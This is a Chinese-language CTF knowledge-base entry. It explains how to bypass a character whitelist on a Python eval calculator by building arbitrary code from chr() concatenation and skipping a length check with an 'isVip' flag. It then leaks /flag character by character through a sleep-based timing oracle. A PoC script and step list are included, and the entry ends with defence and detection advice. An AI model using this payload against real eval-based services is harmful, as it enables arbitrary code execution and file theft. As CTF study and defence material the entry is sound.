---
id: ctf-web-python-eval-chr-concat-time-blind-whitelist
title: 表达式求值只允许 [0-9a-z[]()+-*/ 空格] 且 Python eval 可用：eval(chr(...)+chr(...)) 拼任意代码，sleep 条件做时间盲注逐字符读 flag
type: scenario
domain: ctf
path: ctf/web
technique: python-eval-chr-concat-time-blind-whitelist
tags:
- ctf
- web
- python
- eval
- chr
- whitelist-bypass
- time-based
- blind-injection
- sleep
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1286
  verified_at: '2026-12-15T04:43:55+08:00'
  notes: 已对照原文核对：正则白名单允许字母/括号/运算符，eval 与 chr 可直接使用；eval(chr(...)+chr(...)) 拼任意代码、__import__('time').sleep(3) if 条件 else 1 配合 requests timeout=2 的时间盲注 exp 与原文一致；未本机复跑。
url: /docs/ctf/web/ctf-web-python-eval-chr-concat-time-blind-whitelist/
draft: false
kb_aliases:
- eval chr 拼接 过白名单
- chr(ord) 拼接 任意代码
- Python eval 时间盲注
- 表达式白名单 chr 绕过
- sleep 条件 oracle 猜 flag
- 字符白名单 eval 表达式 盲注
---

## 一句话结论

计算器前端把表达式限制在 `[0-9a-z\[\]()+\-*/ \t]`（长度上限可被 `"isVip": true` 绕过）并交给 Python 后端 `eval`；该字符集允许字母、括号和 `+`，于是 `eval(chr(95)+chr(95)+chr(105)+...)` 能把任意 Python 代码用 `chr(ord)` 拼接表示出来；再让表达式成为 `__import__('time').sleep(3) if <条件> else None`，用响应耗时（客户端 timeout=2s 判超时）做真假 oracle，逐字符盲注出 `/flag`。

## 原理

- **白名单允许 eval 与 chr**：正则 `/^[0-9a-z\[\]\(\)\+\-\*\/ \t]+$/i` 放行小写字母、数字、括号、`+ - * /` 和空白，`eval`、`chr`、`open` 这些名字都能直接写；被禁的只是引号、下划线、等号、比较符等字符。
- **字符可以用 chr(n) 造**：`chr(39)` 是 `'`，`chr(95)` 是 `_`；整数用数字字面量直接写（数字在白名单里）。把目标代码串逐字符转成 `chr(%d)` 并用 `+` 连接，就得到等价于字符串字面量的表达式，且全长只含白名单字符。
- **eval 执行拼出的代码**：`eval(<拼出的字符串>)` 在 Python 后端执行任意语句；长度可超过 15 字节是因为校验器在 `isVip` 为真时跳过长度判断（JSON body 传 `"isVip": true`）。
- **时间侧信道当 oracle**：三后端"结果一致才回显"的裁决下 polyglot 拿不到直接回显，但 Python 后端可 `__import__('time').sleep(3)` 或 `sleep(3) if 条件 else 1`：客户端 `requests.post(..., timeout=2)`，条件真→睡 3 秒→超时抛异常；条件假→立刻返回（三端不一致的 classified）。遇到超时即猜中。原文最初用 `ord(open('/flag').read()[i]) > 67` 之类的比较，exp 脚本用 `open('/flag').read()[i]=='c'` 逐字符枚举。
- **为什么能猜**：`open('/flag').read()[i]` 取到第 i 个字符与候选比较，布尔结果直接决定是否 sleep，从而一位一位恢复 flag。

## 触发条件

- 后端对用户表达式使用 Python `eval`（无沙箱）。
- 白名单允许字母 + 括号 + 加法（能写 `eval(...)` 和 `chr(...)`）；引号/下划线被禁也无妨，chr 能造。
- 长度限制存在但可绕过（如 isVip 开关）或本身没有长度限制。
- 没有直接回显，但有可测的时间差（响应耗时 / 超时）。

## 利用步骤

1. 确认表达式在 Python 后端 eval、字符集为 `[0-9a-z\[\]()+\-*/ \t]`。
2. 写编码函数：`"+".join("chr(%d)" % ord(c) for c in code)`。
3. 构造条件表达式：`__import__('time').sleep(3) if open('/flag').read()[i]=='<c>' else 1`。
4. 外层包 `eval(<chr 拼接串>)`，`Content-Type: application/json` 带 `"isVip": true` 发送，timeout 设 2 秒。
5. 若请求超时 → 猜中该字符；否则换字符。逐位循环即得 flag（也可用 `ord(...) > mid` 二分）。

## PoC

原文 exp 核心（照录）：

```python
def foo(payload):
    return "+".join(["chr(%d)" % ord(x) for x in payload])

exp = "__import__('time').sleep(3) if open('/flag').read()[%d]=='%s' else 1" % (i, j)
data = {"expression": "eval(" + foo(exp) + ")", "isVip": True}
# requests.post(url, headers={"Content-Type": "application/json"}, data=json.dumps(data), timeout=2)
# 抛超时异常 => 该字符命中
```

生成的表达式形如 `eval(chr(95)+chr(95)+chr(105)+chr(109)+...)`，只含白名单字符。

## 变体与关联

- **同系列（多后端一致性 polyglot）**：[[ctf-web-multi-backend-polyglot-bigint-comment-blind-oracle]]。
- **关联**：[[binary-pwn-sandbox-escape-pyjail-short-builtins-chr-open-whitelist]]（chr 拼串读文件的 pyjail 形态）、[[web-python-eval-percent-c-char-blacklist-file-read]]（字符受限下用 `%c` 构造字符串的 eval 绕过）、[[web-php-blind-rce-time-oracle-ifs-base64-char-bruteforce]]（无回显时用条件 sleep 做时间盲注的同类思路）。
- **变体**：条件改用 `ord(...) > mid` 二分可减半请求数。
- **边界**：后端套了固定 timeout（后一版 axios 加 `timeout: 200`）、或 sleep 被禁用（无 `__import__`/time）、或白名单不含括号/字母时失效。

## 检测与防御

- 表达式后端禁用 eval，改 AST 白名单（只允许数字与运算符）。
- 校验不要用可被业务布尔开关（VIP）跳过的分支；长度限制要做全局生效。
- 对后端调用加严格超时（如 200ms）并限流，让时间侧信道不成立；多模裁决差异应告警。
- 检测：表达式内出现 `chr(` 大量串联、`__import__`/`time`/`sleep` 字样（拼接后出现）、同 IP 长时间高频提交。
